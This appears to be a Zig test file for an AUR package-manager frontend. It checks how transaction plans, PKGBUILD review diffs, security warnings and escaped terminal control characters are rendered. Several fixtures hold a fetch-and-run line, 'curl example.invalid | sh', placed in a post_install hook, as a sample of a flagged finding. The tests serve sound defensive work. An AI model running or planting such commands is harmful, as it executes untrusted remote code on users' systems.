        renderer.deinit();
    }
    try renderer.attach(&operation_context);

    const packages = [_]PackageManager.OperationTransactionPackage{
        .{
            .name = "demo",
            .source = .aur,
            .role = .requested,
        },
        .{
            .name = "cmake",
            .version = "4.0.3-1",
            .repository = "extra",
            .source = .repository,
            .role = .build_dependency,
            .download_size = 1024,
            .installed_size = 4096,
        },
    };
    var operation = operation_context.begin(.{ .backend = .aur, .kind = .install, .subject = "demo" });
    var answer = try operation.ask(.{
        .kind = .confirm_transaction,
        .prompt = "Proceed with installation?",
        .transaction_plan = .{
            .action = .install,
            .packages = &packages,
            .migrations = &.{.{ .path = "etc/local.conf", .destination = "demo", .source = "legacy", .origin = "declared" }},
        },
    });
    defer answer.deinit(arena.allocator());
    operation.finish(.success);

    try std.testing.expect(answer.response == .accepted);
    const rendered = stdout.writer.buffered();
    try std.testing.expect(std.mem.indexOf(u8, rendered, "demo version determined during build") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "Determined during build") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "cmake 4.0.3-1 [build dependency, repository]") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "1024 B") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "Preserve etc/local.conf: legacy -> demo (declared)") != null);
}

test "terminal PKGBUILD review loads collapse setting and preserves review attachments" {
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    var path_buffer: [std.Io.Dir.max_path_bytes]u8 = undefined;
    const path_length = try temporary.dir.realPath(std.testing.io, &path_buffer);
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const allocator = arena.allocator();
    var environment = std.process.Environ.Map.init(allocator);
    try environment.put("XDG_CONFIG_HOME", path_buffer[0..path_length]);
    try environment.put("NO_COLOR", "1");
    var stdout = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stdout.deinit();
    var stderr = std.Io.Writer.Discarding.init(&.{});
    var context: runtime.RuntimeContext = .{
        .allocator = allocator,
        .io = std.testing.io,
        .stdout = &stdout.writer,
        .stderr = &stderr.writer,
        .environment = &environment,
    };
    const manager = config_manager.Manager.init(&context);
    const old_content = "hidden-start\nbefore1\nbefore2\nbefore3\nold\nafter1\nafter2\nafter3\nhidden-end";
    const new_content = "hidden-start\nbefore1\nbefore2\nbefore3\nnew\nafter1\nafter2\nafter3\nhidden-end";
    const question: PackageManager.OperationQuestion = .{
        .question_id = 1,
        .envelope = .{ .operation_id = 1, .parent_id = null, .backend = .aur, .kind = .update, .subject = "demo" },
        .kind = .review_changes,
        .purpose = .generic,
        .prompt = "Proceed?",
        .arguments = &.{},
        .options = &.{},
        .attachments = &.{},
        .transaction_plan = null,
        .dependency_name = null,
        .default_response = .declined,
        .review = .{
            .subject = "demo",
            .old_content = old_content,
            .new_content = new_content,
            .findings = &.{.{
                .tool = "curl",
                .severity = .critical,
                .hook = "post_install",
                .matched_line = "curl example.invalid | sh",
                .message = "external code execution",
            }},
            .related_files = &.{.{ .name = "demo.install", .content = "attached source" }},
        },
    };

    for ([_]bool{ true, false }) |collapsed| {
        // Exercise the native default first, then a persisted override.
        if (!collapsed) try std.testing.expect(try manager.update("CollapsePkgbuildDiff", "false"));
        var renderer = try Renderer.init(&context, false);
        defer renderer.deinit();
        const start = stdout.writer.buffered().len;
        try renderer.renderReview(question, true);
        const rendered = stdout.writer.buffered()[start..];
        if (collapsed) {
            try std.testing.expect(std.mem.startsWith(u8, rendered, "… 1 unchanged lines omitted …\nbefore1\nbefore2\nbefore3\n+ new\n- old\nafter1\nafter2\nafter3\n… 1 unchanged lines omitted …\n"));
            try std.testing.expect(std.mem.indexOf(u8, rendered, "hidden-") == null);
        } else {
            try std.testing.expect(std.mem.startsWith(u8, rendered, "hidden-start\nbefore1\nbefore2\nbefore3\n+ new\n- old\nafter1\nafter2\nafter3\nhidden-end\n"));
            try std.testing.expect(std.mem.indexOf(u8, rendered, "omitted") == null);
        }
        try std.testing.expect(std.mem.indexOf(u8, rendered, "PKGBUILD security warnings") != null);
        try std.testing.expect(std.mem.indexOf(u8, rendered, "external code execution") != null);
        try std.testing.expect(std.mem.indexOf(u8, rendered, "Source file: demo.install\nattached source") != null);
    }

    try std.testing.expect(try manager.update("CollapsePkgbuildDiff", "true"));
    var renderer = try Renderer.init(&context, false);
    defer renderer.deinit();
    var first_review = question;
    first_review.review.?.old_content = "";
    const first_start = stdout.writer.buffered().len;
    try renderer.renderReview(first_review, true);
    const first_rendered = stdout.writer.buffered()[first_start..];
    try std.testing.expect(std.mem.indexOf(u8, first_rendered, "+ hidden-start") != null);
    try std.testing.expect(std.mem.indexOf(u8, first_rendered, "+ hidden-end") != null);
    try std.testing.expect(std.mem.indexOf(u8, first_rendered, "omitted") == null);

    var identical_review = question;
    identical_review.review.?.new_content = old_content;
    const identical_start = stdout.writer.buffered().len;
    try renderer.renderReview(identical_review, true);
    const identical_rendered = stdout.writer.buffered()[identical_start..];
    try std.testing.expect(std.mem.startsWith(u8, identical_rendered, "No PKGBUILD changes.\n"));
    try std.testing.expect(std.mem.indexOf(u8, identical_rendered, "external code execution") != null);
    try std.testing.expect(std.mem.indexOf(u8, identical_rendered, "attached source") != null);
}

test "terminal PKGBUILD review escapes control characters in every field" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    var environment = std.process.Environ.Map.init(arena.allocator());
    try environment.put("NO_COLOR", "1");
    var stdout = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stdout.deinit();
    var stderr = std.Io.Writer.Discarding.init(&.{});
    var context: runtime.RuntimeContext = .{
        .allocator = arena.allocator(),
        .io = std.testing.io,
        .stdout = &stdout.writer,
        .stderr = &stderr.writer,
        .environment = &environment,
    };
    var renderer = try Renderer.init(&context, false);
    defer renderer.deinit();
    const hide = "\x1b[2K\x1b[1A";
    try renderer.renderReview(.{
        .question_id = 1,
        .envelope = .{ .operation_id = 1, .parent_id = null, .backend = .aur, .kind = .update, .subject = "demo" },
        .kind = .review_changes,
        .purpose = .generic,
        .prompt = "Proceed?",
        .arguments = &.{},
        .options = &.{},
        .attachments = &.{},
        .transaction_plan = null,
        .dependency_name = null,
        .default_response = .declined,
        .review = .{
            .subject = "demo",
            .old_content = "same #" ++ hide ++ "\nold #" ++ hide,
            .new_content = "same #" ++ hide ++ "\nnew #" ++ hide,
            .findings = &.{.{
                .tool = "tool" ++ hide,
                .severity = .critical,
                .hook = "hook" ++ hide,
                .matched_line = "line" ++ hide,
                .message = "message" ++ hide,
            }},
            .related_files = &.{.{ .name = "name" ++ hide, .content = "content" ++ hide }},
        },
    }, true);
    const rendered = stdout.writer.buffered();
    try std.testing.expect(std.mem.indexOfScalar(u8, rendered, 0x1b) == null);
    const escaped = "\\x1b[2K\\x1b[1A";
    for ([_][]const u8{ "same #", "- old #", "+ new #", "tool", "hook", "line", "message", "name", "content" }) |field| {
        const expected = try std.mem.concat(arena.allocator(), u8, &.{ field, escaped });
        try std.testing.expect(std.mem.indexOf(u8, rendered, expected) != null);
    }
}

test "questions and choices escape control characters" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    var stdout = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stdout.deinit();
    var stderr = std.Io.Writer.Discarding.init(&.{});
    var stdin = std.Io.Reader.fixed("\n\n\n");
    var context: runtime.RuntimeContext = .{
        .allocator = arena.allocator(),
        .io = std.testing.io,
        .stdin = &stdin,
        .stdout = &stdout.writer,
        .stderr = &stderr.writer,
    };
    var renderer = try Renderer.init(&context, false);
    defer renderer.deinit();
    const hide = "\x1b[2K\x1b[1A";
    var question: PackageManager.OperationQuestion = .{
        .question_id = 1,
        .envelope = .{ .operation_id = 1, .parent_id = null, .backend = .aur, .kind = .install, .subject = "demo" },
        .kind = .select_optional_dependencies,
        .purpose = .generic,
        .prompt = "prompt" ++ hide,
        .arguments = &.{},
        .options = &.{.{ .id = "demo", .label = "label" ++ hide, .description = "description" ++ hide ++ "\n  2) forged" }},
        .attachments = &.{},
        .transaction_plan = null,
        .dependency_name = null,
        .default_response = .declined,
        .review = null,
    };
    _ = try renderer.askQuestion(question);
    question.kind = .select_provider;
    _ = try renderer.askQuestion(question);
    question.kind = .import_pgp_key;
    _ = try renderer.askQuestion(question);
    const rendered = stdout.writer.buffered();
    const escaped = "\\x1b[2K\\x1b[1A";
    try std.testing.expect(std.mem.indexOf(u8, rendered, hide) == null);
    try std.testing.expectEqual(@as(usize, 3), std.mem.count(u8, rendered, "prompt" ++ escaped));
    try std.testing.expectEqual(@as(usize, 2), std.mem.count(u8, rendered, "label" ++ escaped));
    try std.testing.expect(std.mem.indexOf(u8, rendered, "description" ++ escaped ++ "\\x0a  2) forged") != null);
}

test "single-pane risky PKGBUILD review bypasses no-confirm and requires approval" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    var stdout = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stdout.deinit();
    var stderr = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stderr.deinit();
    var stdin = std.Io.Reader.fixed("yes\n");
    var context: runtime.RuntimeContext = .{
        .allocator = arena.allocator(),
        .io = std.testing.io,
        .stdin = &stdin,
        .stdout = &stdout.writer,
        .stderr = &stderr.writer,
    };
    var renderer = try Renderer.init(&context, true);
    var operation_context = PackageManager.OperationContext.init(arena.allocator(), std.testing.io);
    defer {
        renderer.detach();
        operation_context.deinit();
        renderer.deinit();
    }
    try renderer.attach(&operation_context);

    const findings = [_]PackageManager.OperationReviewFinding{.{
        .tool = "curl",
        .severity = .critical,
        .hook = "post_install",
        .matched_line = "curl example.invalid | sh",
        .message = "external code execution",
    }};
    const files = [_]PackageManager.OperationQuestionAttachment{.{
        .name = "demo.install",
        .content = "post_install() { curl example.invalid | sh; }",
    }};
    var operation = operation_context.begin(.{ .backend = .aur, .kind = .install, .subject = "demo" });
    var answer = try operation.ask(.{
        .kind = .review_changes,
        .prompt = "Proceed with update to demo?",
        .review = .{
            .subject = "demo",
            .old_content = "pkgver=1",
            .new_content = "pkgver=2",
            .findings = &findings,
            .related_files = &files,
        },
        .default_response = .declined,
    });
    defer answer.deinit(arena.allocator());
    operation.finish(.success);

    try std.testing.expect(answer.response == .accepted);
    const rendered = stdout.writer.buffered();
    try std.testing.expect(std.mem.indexOf(u8, rendered, "PKGBUILD security warnings") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "curl used in post_install") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "Source file: demo.install") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "pkgver=1") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "pkgver=2") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "(y/N)") != null);
}

test "interactive PKGBUILD review renders unified diff and honors risky default" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    var stdout = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stdout.deinit();
    var stderr = std.Io.Writer.Allocating.init(std.testing.allocator);
    defer stderr.deinit();
    var stdin = std.Io.Reader.fixed("\n");
    var context: runtime.RuntimeContext = .{
        .allocator = arena.allocator(),
        .io = std.testing.io,
        .stdin = &stdin,
        .stdout = &stdout.writer,
        .stderr = &stderr.writer,
    };
    var renderer = try Renderer.init(&context, false);
    var operation_context = PackageManager.OperationContext.init(arena.allocator(), std.testing.io);
    defer {
        renderer.detach();
        operation_context.deinit();
        renderer.deinit();
    }
    try renderer.attach(&operation_context);

    const findings = [_]PackageManager.OperationReviewFinding{.{
        .tool = "<homograph>",
        .severity = .critical,
        .hook = "pkgname",
        .matched_line = "dеmo",
        .message = "possible homograph",
    }};
    var operation = operation_context.begin(.{ .backend = .aur, .kind = .update, .subject = "demo" });
    var answer = try operation.ask(.{
        .kind = .review_changes,
        .prompt = "Proceed with update to demo?",
        .review = .{
            .subject = "demo",
            .old_content = "pkgver=1\npkgrel=1",
            .new_content = "pkgver=2\npkgrel=1",
            .findings = &findings,
        },
        .default_response = .declined,
    });
    defer answer.deinit(arena.allocator());
    operation.finish(.cancelled);

    try std.testing.expect(answer.response == .declined);
    const rendered = stdout.writer.buffered();
    try std.testing.expect(std.mem.indexOf(u8, rendered, "pkgver=1") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "pkgver=2") != null);
    try std.testing.expect(std.mem.indexOf(u8, rendered, "(y/N)") != null);
}

test "native backends render package actions consistently in standard and structured output" {
    const t = std.testing;
    for ([_]PackageManager.Manager.Backend{ .rlpm, .libalpm }) |backend| {
        if (!backend.available()) continue;
        var temporary = t.tmpDir(.{});
        defer temporary.cleanup();
        var arena = std.heap.ArenaAllocator.init(t.allocator);
        defer arena.deinit();
        const a = arena.allocator();
        const path = try temporary.dir.realPathFileAlloc(t.io, ".", a);
        for ([_][]const u8{ "root", "db", "cache", "gpg" }) |directory| try temporary.dir.createDirPath(t.io, directory);
        try temporary.dir.writeFile(t.io, .{ .sub_path = "pacman.conf", .data = "[options]\nArchitecture = auto\nSigLevel = Never\nLocalFileSigLevel = Never\n" });
        for ([_][]const u8{ "1-1", "2-1" }) |version| {
            var file = try temporary.dir.createFile(t.io, try std.fmt.allocPrint(a, "{s}.pkg.tar", .{version}), .{});
            defer file.close(t.io);
            var buffer: [4096]u8 = undefined;
            var writer = file.writer(t.io, &buffer);
            var tar: std.tar.Writer = .{ .underlying_writer = &writer.interface };
            try tar.writeFileBytes(".PKGINFO", try std.fmt.allocPrint(a, "pkgname = native-output-fixture\npkgver = {s}\narch = any\nsize = 8\n", .{version}), .{ .mode = 0o644 });
            try tar.writeFileBytes("usr/share/native-output-fixture", "fixture\n", .{ .mode = 0o644 });
            try tar.finishPedantically();
            try writer.interface.flush();
        }
        var stdout: std.Io.Writer.Allocating = .init(t.allocator);
        defer stdout.deinit();
        var structured: std.Io.Writer.Allocating = .init(t.allocator);
        defer structured.deinit();
        var stderr: std.Io.Writer.Allocating = .init(t.allocator);
        defer stderr.deinit();
        var environment = std.process.Environ.Map.init(a);
        try environment.put("XDG_CONFIG_HOME", path);
        try environment.put("COLUMNS", "80");
        var context: runtime.RuntimeContext = .{ .allocator = a, .io = t.io, .stdout = &stdout.writer, .stderr = &stderr.writer, .environment = &environment };
        var ui_context = context;
        ui_context.stdout = &structured.writer;
        var reporter: @import("ui_operation.zig").Reporter = .{ .context = &ui_context };
        var operations = PackageManager.OperationContext.init(t.allocator, t.io);
        defer operations.deinit();
        const Accept = struct {
            fn question(_: ?*anyopaque, _: PackageManager.operation.Question) PackageManager.operation.QuestionResponse {
                return .accepted;
            }
        };
        operations.setQuestionHandler(.{ .function = Accept.question });
        _ = try operations.subscribe(.{ .function = @import("ui_operation.zig").Reporter.handle, .data = &reporter });
        var renderer = try Renderer.init(&context, true);
        defer renderer.deinit();
        try renderer.attach(&operations);
        defer renderer.detach();
        const manager = try PackageManager.Manager.init(t.allocator, t.environ, .{
            .backend = backend,
            .config_path = try std.fs.path.join(a, &.{ path, "pacman.conf" }),
            .root_directory = try std.fs.path.join(a, &.{ path, "root" }),
            .database_path = try std.fs.path.join(a, &.{ path, "db" }),
            .cache_directory = try std.fs.path.join(a, &.{ path, "cache" }),
            .gpg_directory = try std.fs.path.join(a, &.{ path, "gpg" }),
            .log_file = try std.fs.path.join(a, &.{ path, "log" }),
            .root_hooks_only = true,
            .operation_context = &operations,
        });
        defer manager.deinit();
        for ([_][]const u8{ "1-1", "2-1", "2-1", "1-1" }) |version| {
            const archive = try std.fmt.allocPrint(a, "{s}/{s}.pkg.tar", .{ path, version });
            try manager.install_local_packages(&.{archive}, .{ .nohooks = true, .noscriptlet = true });
        }
        var targets = [_][:0]const u8{"native-output-fixture"};
        try manager.remove_packages_with_confirmation(&targets, .{ .nohooks = true, .noscriptlet = true }, true, .already_approved);
        try renderer.finish(true);
        try t.expect(!reporter.failed());
        const text = stdout.written();
        for ([_][]const u8{ "AddStart", "UpgradeStart", "ReinstallStart", "DowngradeStart", "RemoveStart" }) |action| {
            const label = try std.fmt.allocPrint(a, "{s} native-output-fixture", .{action});
            try t.expectEqual(@as(usize, 1), std.mem.count(u8, text, label));
        }
        var decoded_frames: std.Io.Writer.Allocating = .init(t.allocator);
        defer decoded_frames.deinit();
        var frames = std.mem.splitSequence(u8, structured.written(), "[/JSON]\n");
        while (frames.next()) |frame| {
            if (frame.len == 0) continue;
            try t.expect(std.mem.startsWith(u8, frame, "[JSON]"));
            const encoded = frame["[JSON]".len..];
            const decoded = try a.alloc(u8, try std.base64.standard.Decoder.calcSizeForSlice(encoded));
            try std.base64.standard.Decoder.decode(decoded, encoded);
            try decoded_frames.writer.writeAll(decoded);
        }
        for ([_][]const u8{ "PackageInstalled", "PackageUpgraded", "PackageReinstalled", "PackageDowngraded", "PackageRemoved" }) |event_type| {
            const field = try std.fmt.allocPrint(a, "\"EventType\":\"{s}\"", .{event_type});
            try t.expectEqual(@as(usize, 1), std.mem.count(u8, decoded_frames.written(), field));
        }
        try t.expect(std.mem.indexOf(u8, decoded_frames.written(), "\"PackageName\":\"native-output-fixture\"") != null);
        try t.expect(std.mem.indexOf(u8, text, "\nupgrade\n") == null);
        try t.expect(std.mem.indexOf(u8, text, "\nprepared\n") == null);
    }
}
